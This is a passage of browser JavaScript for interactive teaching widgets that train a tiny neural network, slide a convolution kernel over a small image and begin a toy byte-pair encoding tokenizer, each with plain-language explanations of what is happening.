      net.w1.push(aiGauss(rnd) * 1.5, aiGauss(rnd) * 1.5);
      net.b1.push(act === 'relu' ? 0.1 + rnd() * 0.3 : aiGauss(rnd) * 0.5);
      net.w2.push(aiGauss(rnd) / Math.sqrt(hidden));
    }
    return net;
  }
  function aiNetFwd(net, x, y, a) {
    var z2 = net.b2;
    for (var j = 0; j < net.H; j++) {
      var z = net.w1[2 * j] * x + net.w1[2 * j + 1] * y + net.b1[j], h = net.act === 'relu' ? (z > 0 ? z : 0) : Math.tanh(z);
      if (a) a[j] = h;
      z2 += net.w2[j] * h;
    }
    return 1 / (1 + Math.exp(-z2));
  }
  function aiNetStep(net, pts, lr) { // one full-batch step on the mean cross-entropy; lr 0 only measures
    var H = net.H, n = pts.length, a = [], loss = 0, ok = 0, j, gb2 = 0, gw1 = [], gb1 = [], gw2 = [];
    for (j = 0; j < H; j++) { gw1.push(0, 0); gb1.push(0); gw2.push(0); }
    pts.forEach(function (p) {
      var q = aiNetFwd(net, p.x, p.y, a), e = q - p.c;
      loss -= p.c ? Math.log(Math.max(q, 1e-12)) : Math.log(Math.max(1 - q, 1e-12));
      if ((q > 0.5) === (p.c === 1)) ok++;
      if (!lr) return;
      gb2 += e;
      for (var k = 0; k < H; k++) {
        gw2[k] += e * a[k];
        var d = e * net.w2[k] * (net.act === 'relu' ? (a[k] > 0 ? 1 : 0) : 1 - a[k] * a[k]);
        gw1[2 * k] += d * p.x; gw1[2 * k + 1] += d * p.y; gb1[k] += d;
      }
    });
    if (lr) {
      for (j = 0; j < H; j++) {
        net.w1[2 * j] -= lr * gw1[2 * j] / n; net.w1[2 * j + 1] -= lr * gw1[2 * j + 1] / n;
        net.b1[j] -= lr * gb1[j] / n; net.w2[j] -= lr * gw2[j] / n;
      }
      net.b2 -= lr * gb2 / n;
    }
    return { loss: loss / n, acc: ok / n };
  }
  PLAY.neuralnet = function (box) {
    var S = 300, G = 60, SPAN = 1.2, SPF = 4;
    var DATA = [['blobs', 'Two blobs'], ['xor', 'XOR (four corners)'], ['circles', 'Circles'], ['spiral', 'Spiral']];
    var ds0 = opt(box, 'dataset', 'xor'); if (!DATA.some(function (d) { return d[0] === ds0; })) ds0 = 'xor';
    var h0 = Math.max(2, Math.min(8, parseInt(opt(box, 'hidden', '4'), 10) || 4));
    var act0 = opt(box, 'activation', 'tanh') === 'relu' ? 'relu' : 'tanh';
    frame(box, 'Train a tiny neural network', '' +
      '<div class="play-row wrap">' +
        aiSelect('ds', 'Data', DATA, ds0) +
        aiSelect('hid', 'Hidden units', [2, 3, 4, 5, 6, 7, 8].map(function (n) { return [n, String(n)]; }), h0) +
        aiSelect('act', 'Activation', [['tanh', 'tanh'], ['relu', 'ReLU']], act0) +
        aiSelect('lr', 'Learning rate', [['0.03', '0.03'], ['0.1', '0.1'], ['0.3', '0.3'], ['1', '1'], ['3', '3'], ['10', '10']], opt(box, 'lr', '1')) +
      '</div>' +
      '<div class="play-row wrap">' + aiBtn('play', 'Play') + aiBtn('step', 'Step', 1) + aiBtn('reset', 'Reset weights', 1) + '</div>' +
      '<div class="pg-ai-two">' +
        '<div>' + aiCv('map', S, S, 'Training points and the decision boundary the network has learned', 1) +
          '<p class="pg-ai-legend"><span><i class="pg-ai-sw a"></i>class A (circles)</span><span><i class="pg-ai-sw b"></i>class B (squares)</span><span>shading: the network\'s guess, paler near 50/50</span></p></div>' +
        '<div class="pg-ai-side">' +
          '<p class="pg-ai-big" data-o="nums"></p>' +
          aiCv('loss', 300, 80, 'Loss over training steps', 1) +
          '<p class="play-label">The network <span class="play-hint" data-o="pc"></span></p>' +
          '<svg class="pg-ai-net" viewBox="0 0 230 178" role="img" aria-label="Network diagram: 2 inputs, the hidden units and 1 output; line thickness shows the size of each weight" data-o="net"></svg>' +
          '<p class="play-hint"><span class="pg-ai-key pos"></span> positive weight <span class="pg-ai-key neg"></span> negative weight; thicker means larger.</p>' +
        '</div>' +
      '</div>' +
      '<p class="play-result" data-o="say" aria-live="polite"></p>' +
      '<p class="play-msg">Each step runs all 200 points through the network, measures the cross-entropy loss (how surprised it is by the true labels), works out the gradient of that loss for every weight by backpropagation, and moves every weight a little downhill: plain full-batch gradient descent, done in JavaScript as you watch. Each hidden unit can draw one soft line (tanh) or one bent line (ReLU) across the plane, and the output combines them, so more units allow more complicated boundaries. Real networks have millions to billions of weights and train on mini-batches, but the loop is the same.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); }, map = $('[data-o=map]', box), lossCv = $('[data-o=loss]', box);
    var pts, net, seed = 1, steps = 0, every = 1, hist = [], stat, lastSay = 0, off = null;
    var loop = aiLoop(box, function () {
      for (var i = 0; i < SPF; i++) train();
      draw();
      if (Date.now() - lastSay > 900) say();
      if (!isFinite(stat.loss)) return false;
    }, 0, function (on) { $('[data-a=play]', box).textContent = on ? 'Pause' : 'Play'; if (!on) say(); });
    function lr() { return parseFloat(f('lr').value) || 1; }
    function reset(newSeed) {
      loop.stop();
      if (newSeed) seed += 1;
      pts = aiDataset(f('ds').value);
      net = aiNet(parseInt(f('hid').value, 10) || 4, f('act').value, seed * 7919);
      steps = 0; every = 1; hist = [];
      stat = aiNetStep(net, pts, 0); hist.push(stat.loss);
      draw(); say();
    }
    function train() {
      stat = aiNetStep(net, pts, lr());
      steps++;
      stat = aiNetStep(net, pts, 0);
      if (steps % every === 0) hist.push(stat.loss);
      if (hist.length > 600) { hist = hist.filter(function (v, i) { return i % 2 === 0; }); every *= 2; }
    }
    function draw() {
      var c = aiColors(box), ca = aiRGB(c.helm), cb = aiRGB(c.signal), bg = aiRGB(c.surface), a = [];
      var ctx = aiCanvas(map, S, S);
      if (ctx) {
        if (!off) { off = document.createElement('canvas'); off.width = G; off.height = G; }
        var octx = null;
        try { octx = off.getContext('2d'); } catch (e) { octx = null; }
        if (octx && octx.createImageData) {
          var img = octx.createImageData(G, G), d = img.data;
          for (var r = 0; r < G; r++) {
            for (var q = 0; q < G; q++) {
              var p = aiNetFwd(net, -SPAN + (q + 0.5) / G * 2 * SPAN, SPAN - (r + 0.5) / G * 2 * SPAN, a);
              var col = aiMix(bg, p > 0.5 ? cb : ca, 0.1 + 0.55 * Math.abs(p - 0.5) * 2), o = (r * G + q) * 4;
              d[o] = col[0]; d[o + 1] = col[1]; d[o + 2] = col[2]; d[o + 3] = 255;
            }
          }
          octx.putImageData(img, 0, 0);
          ctx.imageSmoothingEnabled = true;
          ctx.drawImage(off, 0, 0, S, S);
        }
        ctx.strokeStyle = c['line-soft']; ctx.lineWidth = 1;
        ctx.beginPath(); ctx.moveTo(S / 2, 0); ctx.lineTo(S / 2, S); ctx.moveTo(0, S / 2); ctx.lineTo(S, S / 2); ctx.stroke();
        ctx.lineWidth = 1.2; ctx.strokeStyle = c.surface;
        pts.forEach(function (pt) {
          var x = (pt.x + SPAN) / (2 * SPAN) * S, y = (SPAN - pt.y) / (2 * SPAN) * S, wrong = (aiNetFwd(net, pt.x, pt.y) > 0.5) !== (pt.c === 1);
          ctx.fillStyle = pt.c ? c.signal : c.helm;
          ctx.beginPath();
          if (pt.c) ctx.rect(x - 3.6, y - 3.6, 7.2, 7.2); else ctx.arc(x, y, 4, 0, 7);
          ctx.fill(); ctx.strokeStyle = wrong ? c.hull : c.surface; ctx.lineWidth = wrong ? 2 : 1.2; ctx.stroke();
        });
      }
      var lc = aiCanvas(lossCv, 300, 80);
      if (lc) {
        var top = Math.max(0.8, Math.min(3, Math.max.apply(null, hist.filter(isFinite).concat([0]))));
        lc.strokeStyle = c['line-soft']; lc.lineWidth = 1; lc.beginPath(); lc.moveTo(30, 6); lc.lineTo(30, 66); lc.lineTo(296, 66); lc.stroke();
        lc.fillStyle = c['ink-3']; lc.font = '10px ' + c.font; lc.textAlign = 'right';
        lc.fillText(aiN(top, 1), 27, 12); lc.fillText('0', 27, 68);
        lc.textAlign = 'left'; lc.fillText('loss over ' + aiInt(steps) + ' steps', 34, 78);
        lc.strokeStyle = c.kelp; lc.lineWidth = 2; lc.beginPath();
        var n = Math.max(2, hist.length);
        hist.forEach(function (v, i) { var x = 30 + i / (n - 1) * 266, y = 66 - Math.min(v, top) / top * 60; if (i) lc.lineTo(x, y); else lc.moveTo(x, y); });
        lc.stroke();
      }
      var acc = stat.acc, H = net.H;
      $('[data-o=nums]', box).innerHTML = 'Step <strong>' + aiInt(steps) + '</strong><br>Loss <strong>' + aiN(stat.loss, 3) + '</strong><br>Accuracy <strong>' + Math.round(acc * 100) + '%</strong> <span class="play-hint">(' + Math.round(acc * pts.length) + ' of ' + pts.length + ')</span>';
      $('[data-o=pc]', box).textContent = '2 \u2192 ' + H + ' \u2192 1: ' + (4 * H + 1) + ' weights and biases';
      map.setAttribute('aria-label', 'Decision boundary after ' + steps + ' steps: ' + Math.round(acc * 100) + '% of points on the right side.');
      var svg = '', ys = [], i;
      for (i = 0; i < H; i++) ys.push(14 + (H === 1 ? 66 : i * 132 / (H - 1)));
      for (i = 0; i < H; i++) {
        [57, 103].forEach(function (yIn, k) { var w = net.w1[2 * i + k]; svg += '<path class="' + (w >= 0 ? 'pg-ai-wp' : 'pg-ai-wn') + '" stroke-width="' + (0.6 + Math.min(5, Math.abs(w) * 1.1)).toFixed(2) + '" d="M30 ' + yIn + ' L115 ' + ys[i].toFixed(1) + '"/>'; });
        var w2 = net.w2[i];
        svg += '<path class="' + (w2 >= 0 ? 'pg-ai-wp' : 'pg-ai-wn') + '" stroke-width="' + (0.6 + Math.min(5, Math.abs(w2) * 0.8)).toFixed(2) + '" d="M115 ' + ys[i].toFixed(1) + ' L200 80"/>';
      }
      svg += '<circle class="pg-ai-node" cx="30" cy="57" r="11"/><circle class="pg-ai-node" cx="30" cy="103" r="11"/>';
      svg += '<text class="pg-ai-nt" x="30" y="61">x</text><text class="pg-ai-nt" x="30" y="107">y</text>';
      ys.forEach(function (y) { svg += '<circle class="pg-ai-node" cx="115" cy="' + y.toFixed(1) + '" r="8"/>'; });
      svg += '<circle class="pg-ai-node out" cx="200" cy="80" r="12"/><text class="pg-ai-nt" x="200" y="84">\u03c3</text>';
      svg += '<text class="pg-ai-nl" x="30" y="172">inputs</text><text class="pg-ai-nl" x="115" y="172">' + (f('act').value === 'relu' ? 'ReLU' : 'tanh') + '</text><text class="pg-ai-nl" x="200" y="172">output</text>';
      $('[data-o=net]', box).innerHTML = svg;
    }
    function say() {
      lastSay = Date.now();
      var el = $('[data-o=say]', box), ds = f('ds').value, H = net.H, relu = f('act').value === 'relu', msg, cls = '';
      var n = hist.length, recent = n > 60 ? hist[n - 60] - hist[n - 1] : 1;
      if (!isFinite(stat.loss)) { msg = 'The loss blew up: the learning rate is far too high for this network. Lower it and press Reset weights.'; cls = 'bad'; }
      else if (!steps) msg = 'The weights start random, so the shading is an arbitrary guess (' + Math.round(stat.acc * 100) + '% right, loss ' + aiN(stat.loss, 3) + '). Press Play: every step moves all ' + (4 * H + 1) + ' weights a little downhill on the loss.';
      else if (stat.acc >= 0.98) { msg = 'After ' + aiInt(steps) + ' steps the network separates the classes: loss ' + aiN(stat.loss, 3) + ', ' + Math.round(stat.acc * 100) + '% right. ' + (ds === 'blobs' ? 'Two blobs can be split by one straight line, so even the simplest network manages.' : 'No single straight line could do this; the hidden units bend the boundary.') + ' The loss keeps falling slowly as the network grows more confident.'; cls = 'ok'; }
      else if (n > 2 && hist[n - 1] > hist[n - 2] + 0.02 && lr() >= 3) { msg = 'The loss is jumping around instead of falling: steps of this size overshoot. Try a smaller learning rate.'; cls = 'bad'; }
      else if (steps > 1500 && recent < 0.002) {
        msg = 'Step ' + aiInt(steps) + ': stuck at loss ' + aiN(stat.loss, 3) + ' and ' + Math.round(stat.acc * 100) + '% right. ';
        if (ds === 'spiral' && H < 8) msg += 'A spiral needs many bends; ' + H + ' hidden units cannot make enough of them. Try 8.';
        else if (relu && H <= 3) msg += 'With few ReLU units some can die (output 0 for every point) and stop learning. Press Reset weights for a new start, or add units.';
        else msg += 'Gradient descent has settled in a poor spot. Press Reset weights to try different starting weights, or add hidden units.';
        cls = 'bad';
      } else if (lr() <= 0.1 && steps > 200 && stat.acc < 0.9) msg = 'Step ' + aiInt(steps) + ': loss ' + aiN(stat.loss, 3) + ', ' + Math.round(stat.acc * 100) + '% right. Learning, but slowly: with a learning rate of ' + lr() + ' each step is tiny.';
      else msg = 'Step ' + aiInt(steps) + ': loss ' + aiN(stat.loss, 3) + ' and falling, ' + Math.round(stat.acc * 100) + '% of points right. Watch the boundary bend towards the points it still gets wrong (outlined in red).';
      el.className = 'play-result' + (cls ? ' ' + cls : '');
      el.textContent = msg;
    }
    $('[data-a=play]', box).addEventListener('click', loop.toggle);
    $('[data-a=step]', box).addEventListener('click', function () { loop.stop(); train(); draw(); say(); });
    $('[data-a=reset]', box).addEventListener('click', function () { reset(true); });
    ['ds', 'hid', 'act'].forEach(function (n) { f(n).addEventListener('change', function () { reset(false); }); });
    f('lr').addEventListener('change', function () { say(); });
    aiOnTheme(box, draw);
    if (!$('option[selected]', f('lr'))) f('lr').value = '1';
    reset(false);
  };

  /* convolution: a 3x3 kernel sliding over a small greyscale image */
  var AI_KERNELS = {
    identity: ['Identity (changes nothing)', [0, 0, 0, 0, 1, 0, 0, 0, 0], 1],
    blur: ['Box blur', [1, 1, 1, 1, 1, 1, 1, 1, 1], 9],
    gaussian: ['Gaussian blur', [1, 2, 1, 2, 4, 2, 1, 2, 1], 16],
    sharpen: ['Sharpen', [0, -1, 0, -1, 5, -1, 0, -1, 0], 1],
    edge: ['Edges (Laplacian)', [-1, -1, -1, -1, 8, -1, -1, -1, -1], 1],
    sobel: ['Vertical edges (Sobel x)', [-1, 0, 1, -2, 0, 2, -1, 0, 1], 1],
    custom: ['Custom', null, 1]
  };
  var AI_BAG = [ // a shopping bag: . background, # bag, = logo
    '............', '....####....', '...#....#...', '...#....#...', '.##########.', '.##########.',
    '.###====###.', '.###====###.', '.##########.', '.##########.', '.##########.', '............'
  ].map(function (row) { return row.split('').map(function (ch) { return ch === '#' ? 40 : ch === '=' ? 150 : 230; }); });
  function aiConvAt(img, k, div, r, c, pad) { // output value at input centre (r, c); pad: zero padding
    var n = img.length, sum = 0, cells = [];
    for (var i = -1; i <= 1; i++) {
      for (var j = -1; j <= 1; j++) {
        var rr = r + i, cc = c + j, inside = rr >= 0 && rr < n && cc >= 0 && cc < n, p = inside ? img[rr][cc] : 0, w = k[(i + 1) * 3 + j + 1];
        cells.push({ p: p, w: w, pad: !inside && pad });
        sum += p * w;
      }
    }
    return { sum: sum, val: sum / (div || 1), cells: cells };
  }
  PLAY.convolution = function (box) {
    var N = 12, CS = 20, SZ = N * CS;
    var k0 = AI_KERNELS[opt(box, 'kernel', 'blur')] ? opt(box, 'kernel', 'blur') : 'blur';
    var kernel = (AI_KERNELS[k0][1] || AI_KERNELS.edge[1]).slice(), div = AI_KERNELS[k0][2];
    var cells = '';
    for (var i = 0; i < 9; i++) cells += '<input class="play-input num" type="number" step="1" data-k="' + i + '" aria-label="Kernel weight, row ' + (Math.floor(i / 3) + 1) + ', column ' + (i % 3 + 1) + '">';
    frame(box, 'Convolution: a 3\u00d73 kernel sliding over an image', '' +
      '<div class="play-row wrap">' +
        aiSelect('kern', 'Kernel', Object.keys(AI_KERNELS).map(function (k) { return [k, AI_KERNELS[k][0]]; }), k0) +
        aiSelect('pad', 'Edges', [['valid', 'No padding (output 10\u00d710)'], ['zero', 'Zero padding (output 12\u00d712)']], 'valid') +
      '</div>' +
      '<div class="pg-ai-kern"><div><p class="play-label">Kernel weights</p><div class="pg-ai-k3">' + cells + '</div></div>' +
        '<label class="play-mini">Divide by <input class="play-input num" type="number" step="1" min="1" data-f="div"></label></div>' +
      '<div class="play-row wrap">' + aiBtn('step', 'Step') + aiBtn('play', 'Play', 1) + aiBtn('all', 'Fill all', 1) + aiBtn('reset', 'Reset', 1) +
        '<span class="play-hint">Click either image to jump to a position.</span></div>' +
      '<div class="pg-ai-pair">' +
        '<figure>' + aiCv('in', SZ, SZ, 'Input image, 12 by 12 pixels, with the kernel window') + '<figcaption>Input (12\u00d712 pixels)</figcaption></figure>' +
        '<figure>' + aiCv('out', SZ, SZ, 'Output image built so far') + '<figcaption data-o="outcap">Output</figcaption></figure>' +
      '</div>' +
      '<p class="play-label" data-o="where"></p>' +
      '<div class="pg-ai-scroll"><table class="pg-ai-calc"><tbody data-o="calc"></tbody></table></div>' +
      '<p class="pg-ai-eq" data-o="sum"></p>' +
      '<p class="play-result" data-o="say" aria-live="polite"></p>' +
      '<p class="play-msg">Each output pixel is the sum of the nine input pixels under the window, each multiplied by the kernel weight on top of it, then divided by the divisor. Values outside 0 to 255 are clipped to show them as grey. Like deep-learning libraries, this slides the kernel without flipping it (strictly a cross-correlation). A convolutional network learns its kernels\' weights from data, with dozens to hundreds of kernels per layer, and stacks layers so later kernels see edges, then shapes, then objects.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); }, cin = $('[data-o=in]', box), cout = $('[data-o=out]', box);
    var pos = 0, done = [], out = [];
    var loop = aiLoop(box, function () { return advance(); }, 140, function (on) { $('[data-a=play]', box).textContent = on ? 'Pause' : 'Play'; if (!on) render(true); });
    function pad() { return f('pad').value === 'zero'; }
    function O() { return pad() ? N : N - 2; }
    function centre(p) { var o = O(), r = Math.floor(p / o), c = p % o; return pad() ? [r, c] : [r + 1, c + 1]; }
    function compute() {
      out = [];
      for (var p = 0; p < O() * O(); p++) { var rc = centre(p); out.push(aiConvAt(AI_BAG, kernel, div, rc[0], rc[1], pad()).val); }
    }
    function showKernel() {
      $all('[data-k]', box).forEach(function (el) { el.value = kernel[+el.getAttribute('data-k')]; });
      f('div').value = div;
    }
    function reset() { loop.stop(); pos = 0; done = []; compute(); done[0] = true; render(true); }
    function advance() {
      if (pos >= O() * O() - 1) return false;
      pos++; done[pos] = true; render(false);
      return pos < O() * O() - 1;
    }
    function draw() {
      var c = aiColors(box), rc = centre(pos), ctx = aiCanvas(cin, SZ, SZ), r, q;
      if (ctx) {
        for (r = 0; r < N; r++) for (q = 0; q < N; q++) { ctx.fillStyle = aiGray(AI_BAG[r][q]); ctx.fillRect(q * CS, r * CS, CS, CS); }
        ctx.strokeStyle = c['line-soft']; ctx.lineWidth = 0.5; ctx.beginPath();
        for (r = 1; r < N; r++) { ctx.moveTo(0, r * CS); ctx.lineTo(SZ, r * CS); ctx.moveTo(r * CS, 0); ctx.lineTo(r * CS, SZ); }
        ctx.stroke();
        ctx.font = '700 8px ' + c.font; ctx.textAlign = 'center';
        for (r = -1; r <= 1; r++) for (q = -1; q <= 1; q++) {
          var rr = rc[0] + r, cc = rc[1] + q;
          if (rr < 0 || cc < 0 || rr >= N || cc >= N) continue;
          ctx.fillStyle = AI_BAG[rr][cc] > 128 ? 'rgb(0,0,0)' : 'rgb(255,255,255)';
          ctx.fillText(String(AI_BAG[rr][cc]), cc * CS + CS / 2, rr * CS + CS / 2 + 3);
        }
        ctx.strokeStyle = c.signal; ctx.lineWidth = 3;
        ctx.strokeRect((rc[1] - 1) * CS + 1.5, (rc[0] - 1) * CS + 1.5, 3 * CS - 3, 3 * CS - 3);
        ctx.strokeStyle = c.hull; ctx.lineWidth = 2; ctx.strokeRect(rc[1] * CS + 1, rc[0] * CS + 1, CS - 2, CS - 2);
      }
      var o = O(), octx = aiCanvas(cout, SZ, SZ), off = pad() ? 0 : 1;
      if (octx) {
        octx.fillStyle = c['line-soft']; octx.fillRect(0, 0, SZ, SZ);
        for (var p = 0; p < o * o; p++) {
          var x = (p % o + off) * CS, y = (Math.floor(p / o) + off) * CS;
          octx.fillStyle = done[p] ? aiGray(out[p]) : c.rail; octx.fillRect(x, y, CS, CS);
        }
        octx.strokeStyle = c.line; octx.lineWidth = 0.5; octx.beginPath();
        for (r = 1; r < N; r++) { octx.moveTo(0, r * CS); octx.lineTo(SZ, r * CS); octx.moveTo(r * CS, 0); octx.lineTo(r * CS, SZ); }
        octx.stroke();
        octx.strokeStyle = c.hull; octx.lineWidth = 3;
        octx.strokeRect(rc[1] * CS + 1.5, rc[0] * CS + 1.5, CS - 3, CS - 3);
      }
      cout.setAttribute('aria-label', 'Output image: ' + done.filter(Boolean).length + ' of ' + o * o + ' pixels computed.');
    }
    function render(full) {
      var rc = centre(pos), o = O(), res = aiConvAt(AI_BAG, kernel, div, rc[0], rc[1], pad()), v = res.val, shown = Math.max(0, Math.min(255, Math.round(v)));
      draw();
      $('[data-o=outcap]', box).textContent = 'Output (' + o + '\u00d7' + o + '), ' + done.filter(Boolean).length + ' of ' + o * o + ' computed' + (pad() ? '' : '; the empty border has no output, as the window would hang off the edge');
      $('[data-o=where]', box).textContent = 'Output pixel row ' + (Math.floor(pos / o) + 1) + ', column ' + (pos % o + 1) + ': the window is centred on input row ' + (rc[0] + 1) + ', column ' + (rc[1] + 1);
      var rows = '';
      for (var r = 0; r < 3; r++) {
        rows += '<tr>';
        for (var q = 0; q < 3; q++) {
          var cl = res.cells[r * 3 + q];
          rows += '<td' + (cl.w === 0 ? ' class="z"' : '') + '><span>' + (cl.pad ? '<em>0 (pad)</em>' : cl.p) + ' \u00d7 ' + aiN(cl.w, 0) + '</span><b>' + aiN(cl.p * cl.w, 0) + '</b></td>';
        }
        rows += '</tr>';
      }
      $('[data-o=calc]', box).innerHTML = rows;
      $('[data-o=sum]', box).textContent = 'Sum of the nine products = ' + aiN(res.sum, 0) + (div !== 1 ? ', \u00f7 ' + div + ' = ' + aiN(v, 1) : '') +
        (shown !== Math.round(v) ? ', clipped to ' + shown : ', shown as grey level ' + shown) + ' (0 is black, 255 is white).';
      if (!full && loop.running()) return;
      var ps = res.cells.filter(function (x) { return !x.pad; }).map(function (x) { return x.p; }), lo = Math.min.apply(null, ps), hi = Math.max.apply(null, ps);
      var sumW = kernel.reduce(function (a, b) { return a + b; }, 0), name = f('kern').value, msg;
      if (res.cells.some(function (x) { return x.pad; })) msg = 'The window hangs over the edge, so zero padding fills the missing pixels with 0 (black). That is why the border of the output comes out darker or as false edges.';
      else if (hi - lo < 1) msg = 'The patch is flat (every pixel is ' + lo + '). ' + (sumW === 0 ? 'The weights add up to 0, so they cancel out and the output is 0: edge detectors ignore flat areas.' : sumW === div ? 'The weights add up to the divisor, so a flat patch keeps its brightness.' : 'The weights add up to ' + sumW + ' (divided by ' + div + '), so a flat patch is scaled by ' + aiN(sumW / div) + '.');
      else {
        msg = 'The patch crosses an edge (from ' + lo + ' to ' + hi + '). ';
        msg += { identity: 'Only the centre weight is 1, so the output copies the centre pixel.', blur: 'All nine weights are equal, so the output is the average: the edge gets softer.', gaussian: 'The weights favour the centre, so the output is a weighted average: a gentler blur than the box.', sharpen: 'The centre is weighted 5 and its four neighbours \u22121, so the output exaggerates the difference: edges get crisper.', edge: 'The weights add up to 0 but the patch is not flat, so the output is large where brightness changes.', sobel: 'Right column minus left column: positive when the image gets brighter to the right, negative when darker.', custom: 'Your weights add up to ' + sumW + '.' }[name] || '';
      }
      if (shown !== Math.round(v)) msg += ' The raw value ' + aiN(v, 0) + ' is outside 0 to 255, so it is clipped for display; a network would keep the real number.';
      $('[data-o=say]', box).textContent = msg;
    }
    f('kern').addEventListener('change', function () {
      var k = AI_KERNELS[f('kern').value];
      if (k[1]) { kernel = k[1].slice(); div = k[2]; }
      showKernel(); compute(); render(true);
    });
    f('pad').addEventListener('change', reset);
    $all('[data-k]', box).forEach(function (el) {
      el.addEventListener('input', function () {
        var v = parseFloat(el.value); kernel[+el.getAttribute('data-k')] = isFinite(v) ? v : 0;
        f('kern').value = 'custom'; compute(); render(true);
      });
    });
    f('div').addEventListener('input', function () { var v = parseFloat(f('div').value); div = isFinite(v) && v !== 0 ? v : 1; f('kern').value = 'custom'; compute(); render(true); });
    $('[data-a=step]', box).addEventListener('click', function () { loop.stop(); advance(); render(true); });
    $('[data-a=play]', box).addEventListener('click', function () {
      if (!loop.running() && pos >= O() * O() - 1) { pos = 0; done = [true]; render(false); }
      loop.toggle();
    });
    $('[data-a=all]', box).addEventListener('click', function () { loop.stop(); for (var p = 0; p < O() * O(); p++) done[p] = true; render(true); });
    $('[data-a=reset]', box).addEventListener('click', reset);
    function jump(cv, e) {
      var p = aiAt(cv, e, SZ, SZ); if (!p) return;
      var r = Math.floor(p.y / CS), c = Math.floor(p.x / CS), o = O();
      if (!pad()) { r -= 1; c -= 1; }
      r = Math.max(0, Math.min(o - 1, r)); c = Math.max(0, Math.min(o - 1, c));
      loop.stop(); pos = r * o + c; done[pos] = true; render(true);
    }
    cin.addEventListener('click', function (e) { jump(cin, e); });
    cout.addEventListener('click', function (e) { jump(cout, e); });
    aiOnTheme(box, draw);
    showKernel(); reset();
  };

  /* tokenizer: a toy byte-pair encoding (BPE) learned in the browser */
  var AI_REVIEWS = [
    'These trail shoes run small, so order half a size up.',
    'Great grip on wet rocks, and the shoes dried quickly.',
    'The rain jacket kept me dry on a long walk in heavy rain.',
    'Shipping was fast and the shoes fit true to size.',
    'Comfortable running shoes for rocky trails.',
    'The jacket runs large, so I returned it for a smaller size.',
    'Delivery took three days. The box was damaged but the shoes were fine.',
    'Light and comfortable, and the grip is great on muddy trails.',
    'I ordered a size up and they fit perfectly.',
    'The tent was easy to set up in the rain.',
    'These boots are warm and waterproof, but they run narrow.',
    'Fast shipping, great price, would order again.'
  ];
  var AI_PRE = / ?\p{L}+| ?\p{N}+| ?[^\s\p{L}\p{N}]+|\s+(?!\S)|\s+/gu; // GPT-style pre-split: a word keeps its leading space
  function aiPieces(text) { return String(text).match(AI_PRE) || []; }
  function aiMerge(seq, a, b) {
    var out = [];
    for (var i = 0; i < seq.length; i++) {
      if (i + 1 < seq.length && seq[i] === a && seq[i + 1] === b) { out.push(a + b); i++; } else out.push(seq[i]);
    }
    return out;
  }
  function aiBpeLearn(text, max) { // returns { base: [characters], merges: [{a, b, t, n}] }
    var freq = Object.create(null), words = [];
    aiPieces(String(text).replace(/\u0000/g, '')).forEach(function (w) { if (!freq[w]) { freq[w] = 0; words.push(w); } freq[w]++; });
    var seqs = words.map(function (w) { return Array.from(w); }), counts = words.map(function (w) { return freq[w]; });
    var seen = Object.create(null);
    seqs.forEach(function (s) { s.forEach(function (ch) { seen[ch] = 1; }); });
    var merges = [];
    while (merges.length < max) {
      var pc = Object.create(null), first = Object.create(null), order = 0, best = null, key;
      for (var i = 0; i < seqs.length; i++) {
        for (var j = 0; j + 1 < seqs[i].length; j++) {
          key = seqs[i][j] + '\u0000' + seqs[i][j + 1];
          if (!(key in pc)) { pc[key] = 0; first[key] = order++; }
          pc[key] += counts[i];
        }
      }
      for (key in pc) if (best === null || pc[key] > pc[best] || (pc[key] === pc[best] && first[key] < first[best])) best = key;
      if (best === null || pc[best] < 2) break;
      var ab = best.split('\u0000');
      merges.push({ a: ab[0], b: ab[1], t: ab[0] + ab[1], n: pc[best] });
      seqs = seqs.map(function (s) { return aiMerge(s, ab[0], ab[1]); });
    }
    return { base: Object.keys(seen).sort(), merges: merges };
  }
  function aiBpeEncode(text, model, k) { // apply the first k merges, in the order they were learned
    var out = [];
    aiPieces(String(text).replace(/\u0000/g, '')).forEach(function (w) {
      var s = Array.from(w);
      for (var m = 0; m < k && m < model.merges.length && s.length > 1; m++) s = aiMerge(s, model.merges[m].a, model.merges[m].b);
      out.push.apply(out, s);
    });
    return out;
  }
  function aiBpeIds(model) { // token string to ID: characters first, then one ID per merge
    var ids = Object.create(null);
    model.base.forEach(function (ch, i) { ids[ch] = i; });
    model.merges.forEach(function (m, i) { if (!(m.t in ids)) ids[m.t] = model.base.length + i; });
    return ids;
  }
  function aiTokHtml(t) { return esc(t).replace(/ /g, '<span class="pg-ai-sp">\u00b7</span>').replace(/\n/g, '<span class="pg-ai-sp">\u21b5</span>').replace(/\t/g, '<span class="pg-ai-sp">\u2192</span>'); }
  PLAY.tokenizer = function (box) {
    var MAX = 120;
    var text0 = opt(box, 'value', 'The trail running shoes fit great, but order a size up.');
    var k0 = parseInt(opt(box, 'merges', '30'), 10); if (!isFinite(k0)) k0 = 30;
    frame(box, 'Byte-pair encoding, step by step', '' +
      '<label class="play-mini">Your text (it is also added to the training text) <textarea class="play-input" rows="2" data-f="text" maxlength="2000"></textarea></label>' +
      '<div class="play-row wrap">' +
        aiRange('k', 'Merges applied', 0, MAX, 1, 0) +
        aiBtn('prev', '\u22121 merge', 1) + aiBtn('next', '+1 merge') + aiBtn('play', 'Play', 1) +
      '</div>' +
      '<p class="play-label">Your text as tokens <span class="play-hint">(\u00b7 is a space; the small number is the token ID)</span></p>' +
      '<div class="pg-ai-chips" data-o="chips"></div>' +
      '<div class="pg-ai-bars" data-o="counts"></div>' +
      '<p class="play-result" data-o="say" aria-live="polite"></p>' +
      '<div class="pg-ai-two">' +
        '<div><p class="play-label">Merges, in the order they were learned <span class="play-hint" data-o="mcount"></span></p><ol class="pg-ai-merges" data-o="merges"></ol></div>' +
        '<div><p class="play-label">Training text: twelve shop reviews and your text</p><ul class="pg-ai-corpus">' + AI_REVIEWS.map(function (r) { return '<li>' + esc(r) + '</li>'; }).join('') + '</ul></div>' +
      '</div>' +
      '<p class="play-msg">Byte-pair encoding starts with every character as its own token, counts every pair of neighbouring tokens in the training text, and merges the most frequent pair into a new token, again and again. Text is first split into words, each keeping the space in front of it, and merges never cross those splits. Real tokenizers start from the 256 possible bytes, so any text (emoji, code, any language) can be encoded, and learn 50,000 to 200,000 merges from a huge corpus; English then averages about four characters per token. This toy starts from the characters it has seen and learns at most ' + MAX + ' merges from about a dozen reviews, so its tokens are shorter.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); }, model, ids, k = 0;
    var loop = aiLoop(box, function () { if (k >= model.merges.length) return false; k++; render(); return k < model.merges.length; }, 450, function (on) {
